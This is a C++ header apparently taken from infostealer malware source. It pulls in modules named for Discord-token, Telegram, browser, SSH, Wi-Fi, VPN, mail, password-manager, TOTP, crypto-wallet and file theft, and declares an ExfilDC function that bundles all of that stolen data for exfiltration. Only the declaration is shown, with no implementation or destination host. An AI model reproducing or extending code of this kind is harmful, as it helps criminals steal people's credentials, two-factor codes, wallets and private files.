#pragma once
#include <string>
#include <vector>
#include "screenshot.h"
#include "dtoken.h"
#include "browser.h"
#include "package.h"
#include "tgsteal.h"
#include "ssh.h"
#include "wifi.h"
#include "vpn.h"
#include "mail.h"
#include "passman.h"
#include "totp.h"
#include "corp.h"
#include "files.h"


void ExfilDC(const std::string& spark, const std::string& clip,
             const std::vector<Shot>& shots, const std::string& host,
             const std::vector<DiscordHit>& hits, const std::string& pip,
             const std::string& foot, const BrowserOut& brow, const TgOut& tg,
             const SshOut& ssh, const Package& pkg,
             const CryptoOut& crypto = CryptoOut(), const ExodusOut& exo = ExodusOut(),
             const GamingOut& gm = GamingOut(),
             const WifiOut& wifi = WifiOut(), const VpnOut& vpn = VpnOut(),
             const MailOut& mail = MailOut(), const PassmanOut& pm = PassmanOut(),
             const TotpOut& totp = TotpOut(), const CorpOut& corp = CorpOut(),
             const FileGrabOut& fg = FileGrabOut());
